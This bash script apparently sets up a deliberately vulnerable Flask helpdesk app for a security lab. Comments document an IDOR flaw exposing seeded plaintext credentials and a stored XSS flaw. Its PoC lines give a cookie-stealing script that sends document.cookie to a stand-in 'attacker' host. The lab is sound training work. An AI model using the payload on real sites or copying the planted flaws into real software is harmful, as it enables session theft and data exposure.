#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — Helpdesk Ticketing System
# Set      : WordPress Set
# Port     : 3000  (Apache2/WordPress occupies 80)
# Service  : helpdesk.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] Insecure Direct Object Reference (IDOR)
#     Endpoint : GET /ticket/<id>
#     Vector   : Ticket ID is taken directly from the URL parameter and
#                queried without any ownership or session check.
#                Any user can access any ticket by enumerating IDs,
#                exposing other users' submissions including credentials,
#                internal hostnames, and incident details.
#     PoC      : /ticket/1  /ticket/2  /ticket/3  (enumerate all)
#                /ticket/3 leaks a ticket submitted by svc_backup with
#                password in the description
#
#   [Client-Side] Stored XSS
#     Endpoint : POST /submit  → GET /ticket/<id>  →  GET /admin/queue
#     Vector   : The 'message' field is written to SQLite and then
#                rendered via Markup(), bypassing Jinja2 auto-escaping.
#                Script executes in every session that views the ticket,
#                including the admin queue view.
#     PoC      : message=<script>fetch('http://attacker/?c='+document.cookie)</script>
# =============================================================================

set -euo pipefail

APP_NAME="helpdesk"
APP_PORT=3000
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask -q

mkdir -p "${APP_DIR}/data"

cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""Helpdesk Ticketing System — Internal IT Support Portal"""

import os, sqlite3
from flask import Flask, request, render_template_string, redirect, url_for, g, session
from markupsafe import Markup

app      = Flask(__name__)
app.secret_key = 'helpdesk-insecure-key-2024'
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'helpdesk.db')

def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db
@app.teardown_appcontext
def close_db(e): getattr(g,'_db',None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS tickets (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        submitter TEXT, email TEXT, category TEXT,
        subject TEXT, message TEXT, priority TEXT,
        status TEXT DEFAULT "open",
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    if c.execute('SELECT COUNT(*) FROM tickets').fetchone()[0] == 0:
        c.executemany('INSERT INTO tickets(submitter,email,category,subject,message,priority,status) VALUES(?,?,?,?,?,?,?)', [
            ('James Mitchell', 'j.mitchell@corp.local', 'Access', 'VPN not connecting', 'Getting error 800 on VPN client after today\'s Windows update. Needs urgent fix.', 'high', 'open'),
            ('Sarah Holt',     's.holt@corp.local', 'Software', 'Adobe license expired', 'Adobe Acrobat showing license expired message. Need renewal or alternative.', 'medium', 'open'),
            ('svc_backup',     'svc_backup@corp.local', 'Access', 'Password reset request', 'Please reset svc_backup account. Current password is Backup$vc99 — it seems locked out after failed logins.', 'high', 'open'),
            ('Daniel Okafor',  'd.okafor@corp.local', 'Hardware', 'Monitor flickering', 'Second monitor flickers intermittently on Dell dock, model U2722D.', 'low', 'resolved'),
            ('Rachel Kim',     'r.kim@corp.local', 'Network', 'Slow file server access', 'File server \\\\fileserver\\shared is very slow today. Intermittent timeouts copying files > 50MB.', 'medium', 'open'),
        ])
    c.commit(); c.close()

ACC = '#7c3aed'

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>Helpdesk | Corp IT Support</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#0d0d1a;color:#e2e8f0;min-height:100vh}
.top{background:#130d2e;padding:12px 24px;display:flex;align-items:center;
     justify-content:space-between;border-bottom:2px solid #7c3aed}
.top h1{font-size:17px;color:#7c3aed;letter-spacing:1px}
.top span{font-size:12px;color:#4a5568}
nav{background:#130d2e;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #2d1f5e}
nav a{color:#a78bfa;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:#7c3aed;color:#fff}
.wrap{padding:22px;max-width:1000px;margin:0 auto}
.card{background:#130d2e;border:1px solid #2d1f5e;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:#7c3aed;margin-bottom:11px;border-bottom:1px solid #2d1f5e;padding-bottom:7px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#0d0d1a;padding:7px 9px;text-align:left;color:#a78bfa}
td{padding:6px 9px;border-bottom:1px solid #2d1f5e;vertical-align:top}
tr:hover td{background:#0d0d1a}
.b{padding:2px 7px;border-radius:3px;font-size:11px;font-weight:bold}
.op{background:#14532d;color:#4ade80}.re{background:#1c1917;color:#78716c}
.hi{background:#450a0a;color:#f87171}.me{background:#451a03;color:#fb923c}
.lo{background:#1a2a14;color:#86efac}
input,select,textarea{background:#0d0d1a;color:#e2e8f0;border:1px solid #2d1f5e;
  padding:7px;border-radius:4px;width:100%;font-size:13px;margin-top:3px}
button{background:#7c3aed;color:#fff;border:none;padding:7px 16px;
       border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
label{font-size:12px;color:#a78bfa;display:block;margin-top:10px}
.msg-box{background:#0d0d1a;padding:12px;border-radius:4px;
         font-size:13px;line-height:1.6;margin-top:8px;border:1px solid #2d1f5e}
a{color:#a78bfa}
.footer{text-align:center;padding:14px;color:#2d1f5e;font-size:11px;
        border-top:1px solid #2d1f5e;margin-top:18px}
</style></head><body>
<div class="top"><h1>&#9632; Corp IT Helpdesk</h1>
<span>Internal Support Portal &bull; IT Operations</span></div>
<nav><a href="/">Home</a><a href="/submit">Submit Ticket</a>
<a href="/admin/queue">Admin Queue</a></nav>
<div class="wrap">BODY</div>
<div class="footer">IT Helpdesk &mdash; Internal Use Only &mdash; Corp IT Operations</div>
</body></html>'''

def render(body): return BASE.replace('BODY', body)

def pri_badge(p):
    m={'high':'hi','medium':'me','low':'lo'}
    return f'<span class="b {m.get(p,"lo")}">{p}</span>'

def sta_badge(s):
    return f'<span class="b {"op" if s=="open" else "re"}">{s}</span>'

@app.route('/')
def index():
    tickets = get_db().execute(
        'SELECT * FROM tickets ORDER BY id DESC LIMIT 10').fetchall()
    rows = ''.join(
        f'<tr><td><a href="/ticket/{t["id"]}">#{t["id"]}</a></td>'
        f'<td>{t["subject"]}</td><td>{t["submitter"]}</td>'
        f'<td>{pri_badge(t["priority"])}</td>'
        f'<td>{sta_badge(t["status"])}</td><td>{t["ts"][:16]}</td></tr>'
        for t in tickets
    )
    body = f'''<div class="card"><h2>Recent Tickets</h2>
    <table><tr><th>ID</th><th>Subject</th><th>Submitted By</th>
    <th>Priority</th><th>Status</th><th>Time</th></tr>
    {rows}</table></div>'''
    return render(body)

@app.route('/submit', methods=['GET','POST'])
def submit():
    if request.method == 'POST':
        db = get_db()
        db.execute(
            'INSERT INTO tickets(submitter,email,category,subject,message,priority) VALUES(?,?,?,?,?,?)',
            (request.form.get('submitter','').strip(),
             request.form.get('email','').strip(),
             request.form.get('category','General'),
             request.form.get('subject','').strip(),
             request.form.get('message','').strip(),
             request.form.get('priority','medium'))
        )
        db.commit()
        return redirect(url_for('index'))

    body = '''<div class="card"><h2>Submit a Support Ticket</h2>
    <form method="POST" action="/submit">
      <label>Your Name</label>
      <input type="text" name="submitter" placeholder="First Last" required>
      <label>Email</label>
      <input type="email" name="email" placeholder="you@corp.local" required>
      <label>Category</label>
      <select name="category">
        <option>Access</option><option>Hardware</option><option>Software</option>
        <option>Network</option><option>General</option>
      </select>
      <label>Subject</label>
      <input type="text" name="subject" placeholder="Brief description" required>
      <label>Message</label>
      <textarea name="message" rows="5" placeholder="Describe the issue in detail..." required></textarea>
      <label>Priority</label>
      <select name="priority">
        <option value="low">Low</option>
        <option value="medium" selected>Medium</option>
        <option value="high">High</option>
      </select>
      <button type="submit">Submit Ticket</button>
    </form></div>'''
    return render(body)

@app.route('/ticket/<int:ticket_id>')
def view_ticket(ticket_id):
    # ----------------------------------------------------------------
    # VULNERABILITY 1: Insecure Direct Object Reference (IDOR)
    # No session check, no ownership validation. Any visitor can access
    # any ticket by enumerating the ID parameter.
    # Ticket #3 contains plaintext credentials in the message field.
    # PoC: /ticket/1, /ticket/2, /ticket/3 (leaks svc_backup password)
    # ----------------------------------------------------------------
    t = get_db().execute('SELECT * FROM tickets WHERE id=?', (ticket_id,)).fetchone()
    if not t:
        return render('<div class="card"><h2>Ticket Not Found</h2><p>No ticket with that ID.</p></div>')

    # ----------------------------------------------------------------
    # VULNERABILITY 2: Stored XSS
    # The 'message' field was stored unsanitised at submit time.
    # Here it is rendered via Markup(), bypassing Jinja2 auto-escaping.
    # Any JS injected in the message field executes in the viewer's browser.
    # PoC (submit via /submit):
    #   message = <script>fetch('http://attacker/?c='+document.cookie)</script>
    # ----------------------------------------------------------------
    msg_html = Markup(f'<div class="msg-box">{t["message"]}</div>')

    body = f'''<div class="card">
    <h2>Ticket #{t["id"]} — {t["subject"]}</h2>
    <table>
      <tr><td width="140"><b>Submitted by</b></td><td>{t["submitter"]} &lt;{t["email"]}&gt;</td></tr>
      <tr><td><b>Category</b></td><td>{t["category"]}</td></tr>
      <tr><td><b>Priority</b></td><td>{pri_badge(t["priority"])}</td></tr>
      <tr><td><b>Status</b></td><td>{sta_badge(t["status"])}</td></tr>
      <tr><td><b>Submitted</b></td><td>{t["ts"]}</td></tr>
    </table>
    <p style="margin-top:12px;font-size:12px;color:#a78bfa"><b>Message:</b></p>
    {msg_html}
    </div>'''
    return render(body)

@app.route('/admin/queue')
def admin_queue():
    # Admin view — also renders message via Markup (stored XSS impacts admin too)
    tickets = get_db().execute('SELECT * FROM tickets ORDER BY id DESC').fetchall()
    rows = ''.join(
        f'<tr><td><a href="/ticket/{t["id"]}">#{t["id"]}</a></td>'
        f'<td>{t["submitter"]}</td><td>{t["subject"]}</td>'
        f'<td>{Markup(t["message"][:80])}...</td>'
        f'<td>{pri_badge(t["priority"])}</td>'
        f'<td>{sta_badge(t["status"])}</td></tr>'
        for t in tickets
    )
    body = f'''<div class="card"><h2>Admin — All Tickets ({len(tickets)})</h2>
    <table><tr><th>ID</th><th>From</th><th>Subject</th><th>Preview</th>
    <th>Priority</th><th>Status</th></tr>
    {rows}</table></div>'''
    return render(body)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=3000, debug=False)
PYAPP

python3 << 'INIT'
import sqlite3,os
DB='/opt/helpdesk/data/helpdesk.db'
os.makedirs(os.path.dirname(DB),exist_ok=True)
c=sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS tickets(id INTEGER PRIMARY KEY AUTOINCREMENT,
submitter TEXT,email TEXT,category TEXT,subject TEXT,message TEXT,priority TEXT,
status TEXT DEFAULT "open",ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
if c.execute('SELECT COUNT(*) FROM tickets').fetchone()[0]==0:
    c.executemany('INSERT INTO tickets(submitter,email,category,subject,message,priority,status) VALUES(?,?,?,?,?,?,?)',[
        ('James Mitchell','j.mitchell@corp.local','Access','VPN not connecting','Getting error 800 on VPN client after today\'s Windows update.','high','open'),
        ('Sarah Holt','s.holt@corp.local','Software','Adobe license expired','Adobe Acrobat showing license expired message.','medium','open'),
        ('svc_backup','svc_backup@corp.local','Access','Password reset request','Please reset svc_backup account. Current password is Backup$vc99 — locked out after failed logins.','high','open'),
        ('Daniel Okafor','d.okafor@corp.local','Hardware','Monitor flickering','Second monitor flickers on Dell dock U2722D.','low','resolved'),
        ('Rachel Kim','r.kim@corp.local','Network','Slow file server access','File server \\\\fileserver\\shared very slow, timeouts on large files.','medium','open')])
c.commit();c.close();print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"; chown -R root:root "${APP_DIR}"

cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Corp IT Helpdesk Portal
After=network.target
[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5
[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2
systemctl is-active --quiet "${APP_NAME}.service" && \
    echo -e "\n======================================================\n  SERVICE NAME : ${APP_NAME}.service\n  PORT         : ${APP_PORT}\n  STATUS       : $(systemctl is-active ${APP_NAME}.service)\n======================================================" || \
    { journalctl -u "${APP_NAME}.service" -n 15 --no-pager; exit 1; }
